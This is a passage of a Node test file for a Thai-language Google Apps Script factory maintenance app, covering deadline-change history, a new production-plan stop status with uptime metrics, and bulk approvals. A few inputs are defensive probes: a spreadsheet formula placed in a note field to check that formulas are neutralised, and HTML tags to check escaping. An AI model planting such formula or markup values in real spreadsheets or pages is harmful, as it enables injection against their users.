  const A = (o) => Object.assign({ at: "2026-10-20T01:00:00Z", by: "ช่างชล (TECH)", ref: "T1", oldValue: "", newValue: "" }, o);
  const both = "เลื่อนกำหนดเสร็จ — ขยายเวลา · เลื่อนกำหนดรับคืน — รอของ · ลูกค้า";
  const mv = JSON.parse(JSON.stringify(g.dueMovesOf_([A({ action: both, field: "กำหนดเสร็จ" }), A({ action: both, field: "กำหนดรับคืน" }), A({ action: both, field: "สถานะ" }), A({ action: "แก้ไขใบแจ้งซ่อม", field: "กำหนดรับคืน" })])));
  assert.deepStrictEqual(mv.map((m) => [m.kind, m.reason]), [["due", "ขยายเวลา"], ["back", "รอของ · ลูกค้า"]], "แต่ละกำหนดได้เหตุผลของตัวเอง · แถวอื่น/ไม่มีเหตุผลไม่ปน");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(g.isoDueChanges_([A({ action: both, field: "กำหนดรับคืน" })]))).items.map((x) => x.kind), ["back"], "หน้า ISO รวมกำหนดรับคืนด้วย");

  // ชั้น apiUpdateTicket ส่งเหตุผลรับคืนลง ctx
  let ctxSeen = null;
  g.requireAuth_ = () => ({ name: "ช่างชล", role: "TECH" });
  g.updateTicketInternal_ = (id, ch, ctx) => { ctxSeen = ctx; return { ok: true }; };
  g.apiUpdateTicket("tok", "T1", { expect_back: "2026-10-28", back_reason: "  ผู้รับซ่อมเลื่อน  " });
  assert.deepStrictEqual([ctxSeen.needDueReason, ctxSeen.backReason], [true, "ผู้รับซ่อมเลื่อน"]);
  assert.throws(() => g.apiUpdateTicket("tok", "T1", { back_reason: "ก".repeat(201) }), /ยาวเกิน 200/);

  // apiTicketMoves: อ่านเฉพาะช่วงที่มีใบนี้ · ใหม่→เก่า · TV/ว่าง ถูกปฏิเสธ
  const A7 = (ref, field, action, d) => [new Date("2026-10-" + d + "T01:00:00Z"), "ช่างชล (TECH)", action, ref, field, "2026-10-20", "2026-10-25"];
  const rows = [A7("T9", "สถานะ", "แก้ไขใบแจ้งซ่อม", "10"), A7("T1", "กำหนดรับคืน", "เลื่อนกำหนดรับคืน — รอ A", "11"), A7("T9", "กำหนดเสร็จ", "เลื่อนกำหนดเสร็จ — ของใบอื่น ห้ามปน", "12"), A7("T1", "กำหนดเสร็จ", "เลื่อนกำหนดเสร็จ — รอ B", "13"), A7("T9", "สถานะ", "แก้ไขใบแจ้งซ่อม", "14")];
  const reads = [];
  g.ss_ = () => ({ getSheetByName: () => ({ getLastRow: () => rows.length + 1,
    getRange: (r, c, n, m) => ({ getValues: () => { reads.push([r, c, n, m]); return rows.slice(r - 2, r - 2 + n).map((x) => x.slice(c - 1, c - 1 + m)); } }) }) });
  g.iso_ = (v) => (Object.prototype.toString.call(v) === "[object Date]" ? v.toISOString() : String(v || ""));
  let who = { role: "MT" };
  g.requireAuth_ = () => who;
  const mvs = JSON.parse(JSON.stringify(g.apiTicketMoves("tok", " T1 ")));
  assert.deepStrictEqual(mvs.map((m) => [m.kind, m.reason]), [["due", "รอ B"], ["back", "รอ A"]], "ใหม่ก่อนเก่า เฉพาะใบนี้");
  assert.strictEqual(reads.length, 2, "อ่านคอลัมน์เลขใบครั้งเดียว + ช่วงที่มีใบนี้ครั้งเดียว (ไม่ลากทั้งชีต)");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(g.apiTicketMoves("tok", "T-ไม่มี"))), []);
  assert.throws(() => g.apiTicketMoves("tok", "  "), /ต้องระบุหมายเลข/);
  who = { role: "TV" };
  assert.throws(() => g.apiTicketMoves("tok", "T1"), /ไม่มีสิทธิ์/, "จอ TV ไม่ได้ดูประวัติ");
}

// ── ฝั่งหน้าเว็บ: ช่างเลื่อนวันรับคืน + กล่องประวัติในใบ ──
{
  const app = fs.readFileSync("gas/app.html", "utf8");
  assert.ok(app.includes('id="mBackWhy"') && app.includes('id="mMoves"') && app.includes('id="mMoveList"'), "ช่องเหตุผลรับคืน + กล่องประวัติอยู่ในหน้าต่างใบ");
  assert.ok(/paintTicketNotes\(t\);[^\n]*\n\s*paintTicketMoves\(t\);/.test(app), "เปิดใบแล้วโหลดประวัติการเลื่อนกำหนด");
  assert.ok(/id="mMoves" data-id="[^"]*" hidden>/.test(app), "กล่องซ่อนไว้ก่อน — ใบที่ไม่เคยเลื่อนไม่เห็นกล่องว่าง");

  const fn = (name, pre) => { const i = app.indexOf((pre || "") + "function " + name + "("), j = app.indexOf("\n}\n", i); return app.slice(i, j + 3); };
  // techAction: ตัดเฉพาะส่วนก่อนส่งงาน (ใช้ของจริงทั้งฟังก์ชัน)
  const elems = {}, toasts = [], updates = [];
  const E = (id, v) => (elems[id] = { value: v || "", focused: false, focus() { this.focused = true; }, dataset: {}, checked: false });
  const mk = (t) => new Function("$", "$$", "tickets", "STATUS", "warnUnsavedParts", "updateTicket", "toast", "tt", "ymd",
    fn("techAction") + "; return techAction;")((s) => elems[s] || null, () => [], [t], { OUT: "ส่งซ่อมภายนอก", REPAIR: "กำลังซ่อม", VERIFY: "รอฝ่ายผลิตตรวจสอบ" }, () => false,
    (id, ch, msg) => updates.push({ id, ch, msg }), (m, ok) => toasts.push([m, ok]), (th) => th, (v) => (v ? String(v).slice(0, 10) : ""));
  const setup = (back, why) => { ["#mAction", "#mMin", "#mCause", "#mDown", "#mVendor"].forEach((i) => E(i, i === "#mVendor" ? "ร้านเอ" : "")); E("#mBack", back); E("#mBackWhy", why || ""); toasts.length = 0; updates.length = 0; };
  const T = { ticket_id: "T1", expect_back: "2026-10-25T00:00:00Z" };
  setup("2026-10-28");
  mk(T)("T1", "ส่งซ่อมภายนอก");
  assert.deepStrictEqual([updates.length, toasts.length, elems["#mBackWhy"].focused], [0, 1, true], "เปลี่ยนวันที่เคยตั้งไว้ ไม่มีเหตุผล = ไม่ยิง api");
  setup("2026-10-28", " ผู้รับซ่อมเลื่อน ");
  mk(T)("T1", "ส่งซ่อมภายนอก");
  assert.deepStrictEqual([updates.length, updates[0].ch.back_reason, updates[0].ch.expect_back], [1, "ผู้รับซ่อมเลื่อน", "2026-10-28"]);
  setup("2026-10-25");
  mk(T)("T1", "กำลังซ่อม");
  assert.deepStrictEqual([updates.length, toasts.length], [1, 0], "วันเดิม = ไม่ต้องมีเหตุผล");
  setup("2026-11-01");
  mk({ ticket_id: "T1", expect_back: "" })("T1", "ส่งซ่อมภายนอก");
  assert.deepStrictEqual([updates.length, toasts.length], [1, 0], "ตั้งครั้งแรกตอนส่งของออก ไม่ต้องมีเหตุผล");

  // กล่องประวัติ: วาด + escape · เฉพาะใบนี้ · ไม่มีประวัติ = ไม่โชว์
  const box = { hidden: true, dataset: { id: "T1" } }, list = { innerHTML: "" };
  const paint = (rows, curId) => { box.hidden = true; list.innerHTML = ""; box.dataset.id = curId || "T1";
    return new Function("$", "gsAuth", "esc", "fmtD", "fmtDT", fn("paintTicketMoves", "async ") + "; return paintTicketMoves;")(
      (s) => (s === "#mMoves" ? box : s === "#mMoveList" ? list : null), async () => rows, (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c])), (x) => "D:" + x, (x) => "DT:" + x)({ ticket_id: "T1" }); };
  PENDING.push((async () => {
    await paint([{ kind: "back", at: "2026-10-20T01:00:00Z", by: "ช่าง <b>", reason: "รอ <i>ของ</i>", oldValue: "2026-10-25", newValue: "" }, { kind: "due", at: "x", by: "ผจก", reason: "ขยาย", oldValue: "2026-10-20T08:00:00Z", newValue: "2026-10-25T08:00:00Z" }]);
    assert.strictEqual(box.hidden, false);
    assert.ok(list.innerHTML.includes("กำหนดรับคืน: D:2026-10-25 → —") && list.innerHTML.includes("กำหนดเสร็จ: DT:2026-10-20T08:00:00Z → DT:2026-10-25T08:00:00Z"), "กำหนดรับคืนแสดงเป็นวัน กำหนดเสร็จแสดงวันเวลา · ค่าว่างเป็น —");
    assert.ok(list.innerHTML.includes("ช่าง &lt;b&gt;") && list.innerHTML.includes("รอ &lt;i&gt;ของ&lt;/i&gt;") && !list.innerHTML.includes("<i>ของ"), "escape ข้อความที่ผู้ใช้พิมพ์");
    await paint([]);
    assert.strictEqual(box.hidden, true, "ไม่มีประวัติ = ไม่โชว์กล่อง");
    await paint([{ kind: "due", at: "x", by: "ก", reason: "ข", oldValue: "", newValue: "" }], "T2");
    assert.strictEqual(box.hidden, true, "เปิดใบอื่นไปแล้ว ห้ามวาดทับ");
  })());
}

/* ═══ สถานะเครื่อง "หยุดตามแผนผลิต" — หยุดเพราะไม่มีออเดอร์/ไม่มีแผนผลิต ไม่ใช่ของเสีย ไม่ใช่ PM ═══ */
{
  const g = {};
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  vm.runInNewContext(code, g);
  Object.assign(g, { Logger: { log: () => {} }, requireAuth_: () => ({ name: "หัวหน้าเอ", role: "LEAD" }), assertKnownMachine_: (n) => n });
  assert.deepStrictEqual(JSON.parse(JSON.stringify(g.MSTATUS_ALL)), ["เดินปกติ", "หยุดเสีย", "หยุดตามแผน PM", "หยุดตามแผนผลิต"]);

  // บันทึกสถานะ: รับค่าใหม่ · ต้องมีสาเหตุเหมือนหยุดแบบอื่น · ค่าแปลก ๆ ยังถูกปฏิเสธ
  const logged = [];
  g.logMachineStatus_ = (name, status, note, by) => logged.push({ name, status, note, by });
  g.machineStatus_ = () => ({});
  assert.throws(() => g.apiSetMachineStatus("t", "Hot and cold mixer 2", { status: "หยุดตามแผนผลิต" }), /ระบุสาเหตุ/);
  g.apiSetMachineStatus("t", "Hot and cold mixer 2", { status: "หยุดตามแผนผลิต", note: "ไม่มีแผนผลิต" });
  assert.deepStrictEqual([logged[0].status, logged[0].note], ["หยุดตามแผนผลิต", "ไม่มีแผนผลิต"]);
  assert.throws(() => g.apiSetMachineStatus("t", "M", { status: "หยุดตามแผนผลิตx", note: "x" }), /สถานะต้องเป็น/);

  // ปิดใบแจ้งซ่อมแล้ว ห้ามไปปลดเครื่องที่หยุดตามแผนผลิตอยู่ให้กลับมาเดิน (เหมือนหยุดตามแผน PM) · หยุดเสียยังปลดได้
  logged.length = 0;
  g.otherDownTickets_ = () => [];
  g.machineStatus_ = () => ({ M: { status: "หยุดตามแผนผลิต" } });
  g.releaseMachine_("M", "T1", "ช่าง", "ตรวจรับ");
  assert.strictEqual(logged.length, 0, "หยุดตามแผนผลิตอยู่ ไม่ปลด");
  g.machineStatus_ = () => ({ M: { status: "หยุดตามแผน PM" } });
  g.releaseMachine_("M", "T1", "ช่าง", "ตรวจรับ");
  assert.strictEqual(logged.length, 0, "หยุดตามแผน PM อยู่ ไม่ปลด (ของเดิมยังเหมือนเดิม)");
  g.machineStatus_ = () => ({ M: { status: "หยุดเสีย" } });
  g.releaseMachine_("M", "T1", "ช่าง", "ตรวจรับ");
  assert.deepStrictEqual(logged.map((l) => l.status), ["เดินปกติ"], "หยุดเสียแล้วซ่อมเสร็จ ยังปลดให้เดิน");

  // Availability: ชั่วโมงหยุดตามแผนผลิตแยกคอลัมน์ · ไม่นับเป็นของเสีย/จำนวนครั้งที่เสีย · ไม่นับเป็นชั่วโมงที่เครื่องเดิน (MTBF)
  const D = (m, d, h) => new Date(2025, m - 1, d, h || 0, 0, 0);
  const rows = [["เวลาบันทึก", "เครื่องจักร", "สถานะ", "เวลาที่เกิดจริง"],
    [D(3, 1), "M", "เดินปกติ", D(3, 1)],
    [D(3, 10), "M", "หยุดตามแผนผลิต", D(3, 10)], [D(3, 12), "M", "เดินปกติ", D(3, 12)],                 // 48 ชม.
    [D(3, 15), "M", "หยุดเสีย", D(3, 15)], [D(3, 15, 12), "M", "เดินปกติ", D(3, 15, 12)],            // 12 ชม. เสีย 1 ครั้ง
    [D(3, 20), "M", "หยุดตามแผน PM", D(3, 20)], [D(3, 20, 6), "M", "เดินปกติ", D(3, 20, 6)]];         // 6 ชม.
  g.mstatusSheet_ = () => ({ getLastRow: () => rows.length, getDataRange: () => ({ getValues: () => rows.map((r) => r.slice()) }) });
  g.requireAuth_ = () => ({ name: "หัวหน้าเอ", role: "LEAD" });
  const up = JSON.parse(JSON.stringify(g.apiMachineUptime("t", 2025, 3))).machines[0];
  assert.deepStrictEqual([up.hoursDown, up.hoursPlanned, up.hoursProd, up.breakdowns], [12, 6, 48, 1], "แต่ละแบบแยกชั่วโมง · หยุดตามแผนผลิตไม่ถูกนับเป็นการเสีย");
  assert.strictEqual(up.hoursUp, up.hoursSpan - 12 - 6 - 48, "ชั่วโมงเดินหักทั้งสามแบบ");
  assert.strictEqual(up.availability, Math.round((up.hoursSpan - 12) / up.hoursSpan * 1000) / 10, "Availability หักเฉพาะหยุดเสีย — หยุดตามแผนผลิตไม่ลดคะแนน");
  assert.deepStrictEqual([up.mtbf, up.mttr], [up.hoursUp, 12], "MTBF ใช้ชั่วโมงที่เครื่องเดินจริง (ไม่รวมช่วงหยุดตามแผนผลิต)");
  // หยุดตามแผนผลิตล้วน: ไม่มีของเสียเลย → Availability 100% และไม่มี MTBF/MTTR ลอย ๆ
  rows.length = 1;
  rows.push([D(3, 1), "M", "เดินปกติ", D(3, 1)], [D(3, 5), "M", "หยุดตามแผนผลิต", D(3, 5)]);
  const only = JSON.parse(JSON.stringify(g.apiMachineUptime("t", 2025, 3))).machines[0];
  assert.deepStrictEqual([only.availability, only.breakdowns, only.mtbf, only.mttr], [100, 0, null, null], "หยุดเพราะไม่มีแผนผลิตทั้งเดือน ไม่ใช่เครื่องเสีย");
  assert.ok(only.hoursProd > 600 && only.hoursDown === 0);
}

// ── ฝั่งหน้าเว็บ + ผังโรงงาน ──
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8"), plant = fs.readFileSync("gas/plant.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8");
  assert.ok(/MS_PROD = "หยุดตามแผนผลิต"/.test(app) && /\[MS_PROD\]: \{[^}]*dot: "🟣"/.test(app), "มีสถานะ+สีของหยุดตามแผนผลิต");
  assert.ok(/const msStopped = \(st\) => st === MS_STOP \|\| st === MS_PLAN \|\| st === MS_PROD;/.test(app), "นับเป็นเครื่องหยุด (สวิตช์/ไฟการ์ดเป็นสถานะหยุด)");
  assert.ok(app.includes('[MS_STOP, MS_PLAN, MS_PROD, MS_RUN, "—"].map('), "ชิปสรุปในสมุดเครื่องจักรมีหยุดตามแผนผลิต");
  assert.ok(/name="msKind" value="\$\{esc\(MS_PROD\)\}"[^>]*> 🟣 หยุดตามแผนผลิต/.test(app), "กล่อง 'สั่งหยุด' มีตัวเลือกที่สาม (ที่ผู้ใช้ขอ)");
  assert.ok(app.includes("[MS_RUN, MS_STOP, MS_PLAN, MS_PROD].map((o) =>"), "ตัวเลือกเปลี่ยนสถานะในกล่องเครื่องมีครบสี่");
  assert.ok(/<option value="หยุดตามแผนผลิต">🟣 หยุดตามแผนผลิต<\/option>/.test(idx) && idx.includes("หยุดตามแผนผลิต (ชม.)"), "ตัวกรองสถานะ + ตาราง Availability");
  assert.strictEqual((app.match(/colspan="8">— (?:กด|ยังไม่มีข้อมูลเวลาหยุด)/g) || []).length, 2, "แถวว่างของตาราง Availability กว้างตามจำนวนคอลัมน์ใหม่ (8)");
  assert.ok(app.includes('data-label="หยุดตามแผนผลิต (ชม.)">${m.hoursProd || "—"}'), "ตาราง Availability โชว์ชั่วโมงหยุดตามแผนผลิต");
  // ผังโรงงาน: ค่าใหม่ต้องไม่ตกไปเป็น "ไม่ทราบสถานะ"
  assert.ok(/"หยุดตามแผนผลิต":"prod"/.test(plant) && /prod:"หยุดตามแผนผลิต"/.test(plant) && /prod:"var\(--prod\)"/.test(plant), "ผังโรงงานรู้จักสถานะใหม่ (ไม่ตกเป็นไม่ทราบสถานะ)");
  assert.strictEqual((plant.match(/--prod:/g) || []).length, 3, "สีของสถานะใหม่มีครบทั้ง 3 ธีม (สว่าง/มืดอัตโนมัติ/มืดเลือกเอง)");
  assert.ok(/\["run", "stop", "plan", "prod"\]\.map/.test(plant) && /prod:0, unknown:0/.test(plant) && /\.dot\[data-s="prod"\]/.test(plant) && plant.includes("var(--prod)\"></i> หยุดตามแผนผลิต"), "ผัง: เลือกเปลี่ยนสถานะได้ · นับยอด · จุดสี · คำอธิบายสัญลักษณ์");
  assert.ok(/\.tvb-t4 \{/.test(css) && /\.tvb-mprod \{/.test(css), "จอทีวีมีสไตล์ของสถานะใหม่");

  // จอทีวี: รันฟังก์ชันจริง — เรียงหยุดเสีย → PM → แผนผลิต → ไม่มีบันทึก → เดิน และมีการ์ดนับ
  const i0 = app.indexOf("function tvMachinesHtml("), body = app.slice(i0, app.indexOf("\n}\n", i0) + 3);
  const html = new Function("TV", "MACHINES", "PRODUCTION_GROUPS", "tt", "esc", "tvHead", "tvTile", body + "; return tvMachinesHtml();")(
    { data: { mstat: { A: { status: "เดินปกติ" }, B: { status: "หยุดตามแผนผลิต", note: "ไม่มีแผนผลิต" }, C: { status: "หยุดเสีย" }, D: { status: "หยุดตามแผน PM" }, AA: {} } } },
    ["A", "B", "C", "D", "AA"].map((n) => ({ name: n, group: "เครื่องจักรหลัก" })), ["เครื่องจักรหลัก"], (th) => th, (s) => String(s), (t) => "<h>" + t + "</h>", (k, l, n) => "[" + k + ":" + l + ":" + n + "]");
  assert.ok(html.includes("[verify:หยุดตามแผนผลิต:1]") && html.includes("tvb-t4") && html.includes("tvb-mprod") && html.includes("◆ หยุดตามแผนผลิต"), "การ์ดนับ + ไอคอน ◆ + ข้อความ (ไม่ใช้สีอย่างเดียว)");
  const order = [...html.matchAll(/<b>([A-Z]+)<\/b>/g)].map((m) => m[1]).join(",");
  assert.strictEqual(order, "C,D,B,AA,A", "เรียง หยุดเสีย → หยุด PM → หยุดตามแผนผลิต → ยังไม่มีบันทึก → เดิน");
}

/* ═══ รับรองพารามิเตอร์หลายรอบทีเดียว + หมายเหตุเดียว ═══ */
{
  const g = {};
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  vm.runInNewContext(code, g);
  let user = { name: "วิศวกรเอ", role: "ENG" };
  const written = [];
  let head = ["เครื่องจักร", "วันที่", "รอบ", "ผล", "ผู้รับรอง", "หมายเหตุ", "รับรองเมื่อ"];
  let machineCalls = 0, approvals = {};
  Object.assign(g, {
    Logger: { log: () => {} }, Session: { getScriptTimeZone: () => "Asia/Bangkok" }, Utilities: { formatDate: () => "2026-11-04 13:40:00" },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    requireAuth_: () => user, paramDefs_: () => ({ "EXT3-110": { name: "Extrusion 3" } }),
    paramLogs_: () => [
      { machine: "EXT3-110", date: "2026-11-04", round: "12", operator: "พรชัย" }, { machine: "EXT3-110", date: "2026-11-04", round: "7", operator: "พรชัย" },
      { machine: "EXT3-110", date: "2026-11-03", round: "4", operator: "เดชา" }, { machine: "EXT3-110", date: "2026-11-03", round: "24", operator: "วิศวกรเอ" },
      { machine: "EXT3-110", date: "2026-11-02", round: "19", operator: "เดชา" }, { machine: "OTHER", date: "2026-11-04", round: "12", operator: "พรชัย" }],
    paramApprovals_: () => approvals,
    paramOkSheet_: () => ({ getLastRow: () => 5, getLastColumn: () => head.length, getRange: (r, c, n, m) => ({ getValues: () => [head.slice()], setValues: (v) => written.push({ r, c, n, m, v }) }) }),
    apiParamMachine: (t, id) => { machineCalls++; return { id: id, history: [] }; },
  });
  const R = (date, round) => ({ date, round });
  const run = (payload) => JSON.parse(JSON.stringify(g.apiParamApproveMany("t", "EXT3-110", payload)));

  // สิทธิ์ + ตรวจอินพุต
  user = { name: "ช่างชล", role: "TECH" };
  assert.throws(() => run({ rounds: [R("2026-11-04", "12")] }), /เฉพาะหัวหน้างานหรือวิศวกร/);
  user = { name: "วิศวกรเอ", role: "ENG" };
  assert.throws(() => run({ rounds: [] }), /ยังไม่ได้เลือกรอบ/);
  assert.throws(() => run({}), /ยังไม่ได้เลือกรอบ/);
  assert.throws(() => run({ rounds: new Array(51).fill(0).map((_, i) => R("2026-11-04", String(i))) }), /ไม่เกิน 50/);
  assert.throws(() => run({ rounds: [R("2026-11-04", "12")], note: "ก".repeat(301) }), /ยาวเกิน 300/);
  assert.throws(() => g.apiParamApproveMany("t", "ไม่มีเครื่องนี้", { rounds: [R("2026-11-04", "12")] }), /ไม่พบเครื่อง/);
  assert.strictEqual(written.length, 0, "ปฏิเสธแล้วต้องไม่เขียนอะไร");

  // เขียนครั้งเดียว: รอบปกติผ่าน · ที่ตัวเองลง/รับรองแล้ว/ไม่มีในบันทึก (หรือเป็นของเครื่องอื่น)/ซ้ำ ถูกข้ามและบอกเหตุ
  approvals = { "EXT3-110|2026-11-02|19": { result: "รับรองแล้ว" } };
  const out = run({ rounds: [R("2026-11-04", "12"), R("2026-11-04", "7"), R("2026-11-03", "4"), R("2026-11-03", "24"), R("2026-11-02", "19"), R("2026-11-01", "1"), R("2026-11-04", "12"), R("", "")], note: "=HYPERLINK(\"x\")" });
  assert.strictEqual(written.length, 1, "ทุกแถวเขียนครั้งเดียว ไม่ appendRow ทีละแถว");
  const w = written[0];
  assert.deepStrictEqual([w.r, w.c, w.n, w.m], [6, 1, 3, 7], "ต่อท้ายแถวสุดท้าย 3 แถว (12 น. · 7 น. · 4 พ.ย.)");
  assert.deepStrictEqual(JSON.parse(JSON.stringify(w.v.map((r) => [r[0], r[1], r[2], r[3], r[4]]))), [["EXT3-110", "2026-11-04", "12", "รับรองแล้ว", "วิศวกรเอ"], ["EXT3-110", "2026-11-04", "7", "รับรองแล้ว", "วิศวกรเอ"], ["EXT3-110", "2026-11-03", "4", "รับรองแล้ว", "วิศวกรเอ"]]);
  assert.ok(w.v.every((r) => r[5] === "'=HYPERLINK(\"x\")" && r[6] === "2026-11-04 13:40:00"), "หมายเหตุเดียวกันทุกแถว · กันสูตร · เวลาเดียวกัน");
  assert.strictEqual(out.bulk.approved, 3);
  assert.deepStrictEqual(out.bulk.skipped.map((s) => s.round + ":" + s.why), ["24:คุณเป็นคนลงบันทึกรอบนี้เอง", "19:รับรองแล้ว", "1:ไม่พบรอบนี้ในบันทึกของเครื่อง"]);
  assert.strictEqual(machineCalls, 1, "คืนรายละเอียดเครื่องชุดใหม่ให้หน้าจอวาดต่อ");

  // รอบของเครื่องอื่นที่วันที่/รอบตรงกัน ไม่ถูกนับ · ทุกรอบถูกข้าม = ไม่เขียนอะไร
  written.length = 0;
  const none = run({ rounds: [R("2026-11-03", "24"), R("2026-11-02", "19")] });
  assert.deepStrictEqual([written.length, none.bulk.approved, none.bulk.skipped.length], [0, 0, 2]);
  // หัวคอลัมน์สลับลำดับ/มีคอลัมน์เกิน: เขียนตามชื่อหัว ไม่ผูกตำแหน่ง
  head = ["ผู้รับรอง", "รอบ", "เครื่องจักร", "ผล", "วันที่", "หมายเหตุ", "รับรองเมื่อ", "คอลัมน์อื่น"];
  approvals = {};
  run({ rounds: [R("2026-11-04", "12")], note: "ok" });
  assert.deepStrictEqual(JSON.parse(JSON.stringify(written[0].v[0])), ["วิศวกรเอ", "12", "EXT3-110", "รับรองแล้ว", "2026-11-04", "ok", "2026-11-04 13:40:00", ""]);
  // ตัวรับรองเดี่ยวเดิมยังอยู่ (ตีกลับใช้ทางนี้)
  assert.ok(/function apiParamApprove\(token, id, payload\)/.test(code));
}

// ── ฝั่งหน้าเว็บ ──
{
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8"), css = fs.readFileSync("gas/styles.html", "utf8");
  assert.ok(idx.includes('id="pdPickAll"') && idx.includes('id="pdBulk"') && idx.includes('id="pdBulkNote"') && idx.includes('id="pdBulkOk"') && idx.includes('id="pdHistTbl"'));
  assert.ok(/const canPick = \(h\) => d\.canApprove && !h\.okResult && !\(h\.operator && h\.operator === ME\?\.name\);/.test(app), "ติ๊กได้เฉพาะ: คนรับรองได้ · รอบยังไม่มีผล · ไม่ใช่รอบที่ตัวเองลง");
  assert.ok(app.includes('$("#pdHistTbl").classList.toggle("pd-hide-sel", !d.canApprove);') && /\.pd-hide-sel \.pd-selcol \{ display: none; \}/.test(css) && /\.pd-bulk\[hidden\] \{ display: none; \}/.test(css), "คนรับรองไม่ได้ไม่เห็นคอลัมน์ติ๊ก · แถบซ่อนได้จริง");
  assert.ok(app.includes('$("#pdBulk").hidden = !d.history.some(canPick);') && app.includes('colspan="7" class="empty">— ยังไม่มีประวัติ'), "แถบโผล่เมื่อมีรอบที่รอรับรอง · แถวว่างกว้างตามคอลัมน์ใหม่");

  const fn = (name, pre) => { const i = app.indexOf((pre || "") + "function " + name + "("), j = app.indexOf("\n}\n", i); return app.slice(i, j + 3); };
  const picks = [{ checked: true, dataset: { date: "2026-11-04", round: "12" } }, { checked: false, dataset: { date: "2026-11-03", round: "4" } }, { checked: true, dataset: { date: "2026-11-02", round: "19" } }];
  const els = { "#pdPickAll": { checked: false, indeterminate: false }, "#pdBulkCount": { textContent: "" }, "#pdBulkOk": { disabled: true }, "#pdBulkMsg": { className: "", textContent: "" }, "#pdBulkNote": { value: "ผ่านการตรวจแล้ว" } };
  const run2 = (extra) => new Function("$", "$$", "tt", "toast", "busyBtn", "gsAuth", "paintParamDetail", "get", "set", fn("pdBulkSync") + fn("pdBulkApprove", "async ") + "; return { pdBulkSync, pdBulkApprove, open: () => get(), setOpen: set };")
    ((s) => els[s], () => picks, (th) => th, (m, ok) => toasts.push([m, ok]), (b) => () => {}, extra.gsAuth, () => {}, () => null, () => {});
  const toasts = [];
  PENDING.push((async () => {
    // pdBulkSync: นับ/ติ๊กหัวตาราง (ติ๊กบางส่วน = indeterminate) /ปุ่ม
    const api = run2({ gsAuth: async () => ({}) });
    api.pdBulkSync();
    assert.deepStrictEqual([els["#pdBulkCount"].textContent, els["#pdBulkOk"].disabled, els["#pdPickAll"].indeterminate, els["#pdPickAll"].checked], ["เลือก 2 รอบ", false, true, false]);
    picks.forEach((p) => { p.checked = false; }); api.pdBulkSync();
    assert.deepStrictEqual([els["#pdBulkOk"].disabled, els["#pdPickAll"].indeterminate], [true, false], "ไม่ได้ติ๊กอะไร = ปุ่มปิด");
    picks.forEach((p) => { p.checked = true; }); api.pdBulkSync();
    assert.deepStrictEqual([els["#pdPickAll"].checked, els["#pdPickAll"].indeterminate, els["#pdBulkCount"].textContent], [true, false, "เลือก 3 รอบ"]);

    // pdBulkApprove: ส่งเฉพาะที่ติ๊ก + หมายเหตุ + ผลรับรอง · ไม่มี paramOpen = ไม่ยิง
    const sent = [];
    const src = fn("pdBulkApprove", "async ");
    const call = (open, reply) => new Function("$", "$$", "tt", "toast", "busyBtn", "gsAuth", "paintParamDetail", "pdBulkSync", "paramOpen", "pdHistN", src.replace(/paramOpen = d;/, "paramOpen = d;") + "; return pdBulkApprove;")
      ((s) => els[s], () => picks, (th) => th, (m, ok) => toasts.push([m, ok]), (b) => () => {}, async (n, id, p) => { sent.push({ n, id, p }); return reply; }, () => {}, () => {}, open, () => 7);
    picks[1].checked = false;
    await call({ id: "EXT3-110" }, { bulk: { approved: 2, skipped: [] } })({});
    assert.deepStrictEqual([sent[0].n, sent[0].id, sent[0].p.result, sent[0].p.note], ["apiParamApproveMany", "EXT3-110", "รับรองแล้ว", "ผ่านการตรวจแล้ว"]);
    assert.deepStrictEqual(sent[0].p.rounds, [{ date: "2026-11-04", round: "12" }, { date: "2026-11-02", round: "19" }], "ส่งเฉพาะรอบที่ติ๊ก");
    assert.strictEqual(els["#pdBulkNote"].value, "", "สำเร็จแล้วล้างช่องหมายเหตุ");
    assert.deepStrictEqual(toasts[toasts.length - 1], ["รับรองแล้ว 2 รอบ", true]);
    sent.length = 0;
    await call({ id: "EXT3-110" }, { bulk: { approved: 1, skipped: [{ why: "รับรองแล้ว" }] } })({});
    assert.ok(/ข้าม 1 รอบ/.test(toasts[toasts.length - 1][0]) && toasts[toasts.length - 1][1] === false, "มีรอบที่ถูกข้าม = บอก และไม่ใช่โทนสำเร็จล้วน");
    sent.length = 0;
    await call(null, {})({});
    assert.strictEqual(sent.length, 0, "ยังไม่ได้เปิดเครื่องใด = ไม่ยิง api");
  })());
}

/* ═══ รับรองรอบล่าสุดของหลายเครื่อง (หน้าการ์ด) + จำนวนรอบในตารางประวัติ ═══ */
{
  const g = {};
  const code = fs.readFileSync("gas/Code.gs", "utf8");
  vm.runInNewContext(code, g);
  let user = { name: "วิศวกรเอ", role: "ENG" };
  const written = [];
  let approvals = {};
  Object.assign(g, {
    Logger: { log: () => {} }, Session: { getScriptTimeZone: () => "Asia/Bangkok" }, Utilities: { formatDate: () => "2026-11-04 13:50:00" },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    requireAuth_: () => user,
    paramDefs_: () => ({ A: {}, B: {}, C: {}, D: {}, E: {} }),
    paramLogs_: () => [
      { machine: "A", date: "2026-11-03", round: "4", operator: "เดชา" }, { machine: "A", date: "2026-11-04", round: "12", operator: "พรชัย" },   // ล่าสุดของ A = 11-04 12
      { machine: "B", date: "2026-11-04", round: "12", operator: "วิศวกรเอ" },                                                                     // ตัวเองลง
      { machine: "C", date: "2026-11-04", round: "7", operator: "เดชา" },                                                                          // รับรองแล้ว
      { machine: "E", date: "2026-11-04", round: "7", operator: "" }],                                                                             // D ไม่มีบันทึกเลย
    paramApprovals_: () => approvals,
    paramOkSheet_: () => ({ getLastRow: () => 9, getLastColumn: () => 7, getRange: (r, c, n, m) => ({ getValues: () => [["เครื่องจักร", "วันที่", "รอบ", "ผล", "ผู้รับรอง", "หมายเหตุ", "รับรองเมื่อ"]], setValues: (v) => written.push({ r, n, v }) }) }),
    apiParamStatus: () => ({ machines: [], canApprove: true }),
  });
  const run = (payload) => JSON.parse(JSON.stringify(g.apiParamApproveLatest("t", payload)));
